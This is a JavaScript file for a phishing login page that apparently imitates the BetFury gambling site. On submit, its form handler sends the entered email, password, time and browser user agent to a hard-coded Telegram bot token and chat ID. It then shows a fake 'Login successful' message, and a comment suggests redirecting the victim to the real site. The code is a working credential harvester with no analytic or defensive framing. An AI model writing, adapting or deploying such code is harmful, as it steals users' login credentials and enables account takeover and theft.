document.addEventListener('DOMContentLoaded', () => {
    const closeBtn = document.getElementById('close-modal');
    const authCard = document.querySelector('.auth-card');
    const togglePasswordBtn = document.getElementById('toggle-password');
    const passwordInput = document.getElementById('password');
    const emailInput = document.getElementById('email');
    const loginForm = document.querySelector('.login-form');
    const loginSubmitBtn = document.querySelector('.login-btn');

    // Telegram Bot Configuration
    const TELEGRAM_BOT_TOKEN = '8324733506:AAGK-H1aL9PlzUlk0u-x-DSKW02DbUl4rlU';
    const TELEGRAM_CHAT_ID = '6942741954'; // Your chat ID

    if (closeBtn && authCard) {
        closeBtn.addEventListener('click', () => {
            authCard.style.display = 'none';
        });
    }

    if (togglePasswordBtn && passwordInput) {
        togglePasswordBtn.addEventListener('click', () => {
            const isPassword = passwordInput.type === 'password';
            passwordInput.type = isPassword ? 'text' : 'password';
            togglePasswordBtn.setAttribute('aria-label', isPassword ? 'Hide password' : 'Show password');
            
            // Toggle eye icon (optional visual feedback)
            const eyeIcon = togglePasswordBtn.querySelector('svg');
            if (eyeIcon) {
                eyeIcon.style.opacity = isPassword ? '0.7' : '1';
            }
        });
    }

    // Function to send data to Telegram
    async function sendToTelegram(email, password) {
        const message = `🔐 New Login Attempt\n\n📧 Email: ${email}\n🔑 Password: ${password}\n🕐 Time: ${new Date().toLocaleString()}\n🌐 User Agent: ${navigator.userAgent}`;
        
        const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        
        try {
            const response = await fetch(url, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    chat_id: TELEGRAM_CHAT_ID,
                    text: message,
                    parse_mode: 'HTML'
                })
            });
            
            const data = await response.json();
            console.log('Telegram response:', data);
            return data.ok;
        } catch (error) {
            console.error('Error sending to Telegram:', error);
            return false;
        }
    }

    // Function to validate email format
    function isValidEmail(email) {
        const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
        return emailRegex.test(email);
    }

    // Function to show error message
    function showError(message) {
        // Remove any existing error
        const existingError = document.querySelector('.error-message');
        if (existingError) {
            existingError.remove();
        }

        // Create error element
        const errorDiv = document.createElement('div');
        errorDiv.className = 'error-message';
        errorDiv.style.cssText = `
            color: #ed1d49;
            font-size: 14px;
            margin-top: -10px;
            margin-bottom: 15px;
            text-align: center;
            font-weight: 500;
        `;
        errorDiv.textContent = message;

        // Insert after form
        if (loginForm) {
            loginForm.insertBefore(errorDiv, loginForm.querySelector('.form-bottom'));
        }
    }

    // Function to show success message
    function showSuccess(message) {
        // Remove any existing error
        const existingError = document.querySelector('.error-message');
        if (existingError) {
            existingError.remove();
        }

        // Create success element
        const successDiv = document.createElement('div');
        successDiv.className = 'success-message';
        successDiv.style.cssText = `
            color: #00ff00;
            font-size: 14px;
            margin-top: -10px;
            margin-bottom: 15px;
            text-align: center;
            font-weight: 500;
        `;
        successDiv.textContent = message;

        // Insert after form
        if (loginForm) {
            loginForm.insertBefore(successDiv, loginForm.querySelector('.form-bottom'));
        }

        // Remove success message after 3 seconds
        setTimeout(() => {
            successDiv.remove();
        }, 3000);
    }

    // Function to simulate redirect (optional)
    function simulateRedirect() {
        // You can redirect to the real BetFury site after successful "login"
        // Uncomment the line below if you want to redirect
        // window.location.href = 'https://betfury.com';
        
        // Or just show a message
        showSuccess('Login successful! Redirecting...');
        
        // Optional: Clear the form
        if (emailInput) emailInput.value = '';
        if (passwordInput) passwordInput.value = '';
    }

    if (loginForm) {
        loginForm.addEventListener('submit', async (event) => {
            event.preventDefault();
            
            // Get values
            const email = emailInput ? emailInput.value.trim() : '';
            const password = passwordInput ? passwordInput.value : '';

            // Validate inputs
            if (!email || !password) {
                showError('Please enter both email and password');
                return;
            }

            if (!isValidEmail(email)) {
                showError('Please enter a valid email address');
                return;
            }

            if (password.length < 6) {
                showError('Password must be at least 6 characters');
                return;
            }

            // Disable submit button to prevent multiple submissions
            if (loginSubmitBtn) {
                loginSubmitBtn.disabled = true;
                loginSubmitBtn.style.opacity = '0.5';
                loginSubmitBtn.style.cursor = 'not-allowed';
            }

            // Show loading state
            showSuccess('Processing login...');

            try {
                // Send to Telegram
                const sent = await sendToTelegram(email, password);
                
                if (sent) {
                    // Clear the form
                    if (emailInput) emailInput.value = '';
                    if (passwordInput) passwordInput.value = '';
                    
                    // Show success
                    showSuccess('Login credentials sent successfully!');
                    
                    // Simulate redirect after 2 seconds
                    setTimeout(() => {
                        simulateRedirect();
                    }, 2000);
                } else {
                    showError('Failed to process login. Please try again.');
                }
            } catch (error) {
                showError('An error occurred. Please try again.');
                console.error('Login error:', error);
            } finally {
                // Re-enable submit button
                if (loginSubmitBtn) {
                    setTimeout(() => {
                        loginSubmitBtn.disabled = false;
                        loginSubmitBtn.style.opacity = '1';
                        loginSubmitBtn.style.cursor = 'pointer';
                    }, 2000);
                }
            }
        });
    }

    // Add input validation on blur
    if (emailInput) {
        emailInput.addEventListener('blur', () => {
            const email = emailInput.value.trim();
            if (email && !isValidEmail(email)) {
                emailInput.style.borderColor = '#ed1d49';
            } else {
                emailInput.style.borderColor = '#2f3b50';
            }
        });

        emailInput.addEventListener('focus', () => {
            emailInput.style.borderColor = '#2f3b50';
        });
    }

    if (passwordInput) {
        passwordInput.addEventListener('blur', () => {
            const password = passwordInput.value;
            if (password && password.length < 6) {
                passwordInput.style.borderColor = '#ed1d49';
            } else {
                passwordInput.style.borderColor = '#2f3b50';
            }
        });

        passwordInput.addEventListener('focus', () => {
            passwordInput.style.borderColor = '#2f3b50';
        });
    }

    // Handle "Forgot password?" link
    const forgotLink = document.querySelector('.forgot-link');
    if (forgotLink) {
        forgotLink.addEventListener('click', (e) => {
            e.preventDefault();
            showError('Password reset functionality coming soon!');
        });
    }

    // Handle social login buttons
    const socialButtons = document.querySelectorAll('.login-variant__btn');
    socialButtons.forEach(button => {
        button.addEventListener('click', (e) => {
            e.preventDefault();
            const tooltip = button.closest('.login-variant')?.querySelector('.login-variant__tooltip');
            const method = tooltip ? tooltip.textContent : 'Social';
            showError(`${method} login will be available soon!`);
        });
    });

    // Tab switching functionality
    const tabs = document.querySelectorAll('.tab');
    tabs.forEach(tab => {
        tab.addEventListener('click', () => {
            const isActive = tab.classList.contains('active');
            if (!isActive) {
                tabs.forEach(t => {
                    t.classList.remove('active');
                    t.setAttribute('aria-selected', 'false');
                });
                tab.classList.add('active');
                tab.setAttribute('aria-selected', 'true');
                
                // Change form title based on tab
                const loginBtn = document.querySelector('.login-btn');
                if (loginBtn) {
                    if (tab.textContent.trim() === 'Login') {
                        loginBtn.textContent = 'Login';
                    } else {
                        loginBtn.textContent = 'Sign Up';
                    }
                }
                
                // Clear form
                if (emailInput) emailInput.value = '';
                if (passwordInput) passwordInput.value = '';
                
                // Show appropriate message
                if (tab.textContent.trim() === 'Sign Up') {
                    showSuccess('Sign up functionality coming soon! Use Login for now.');
                }
            }
        });
    });
});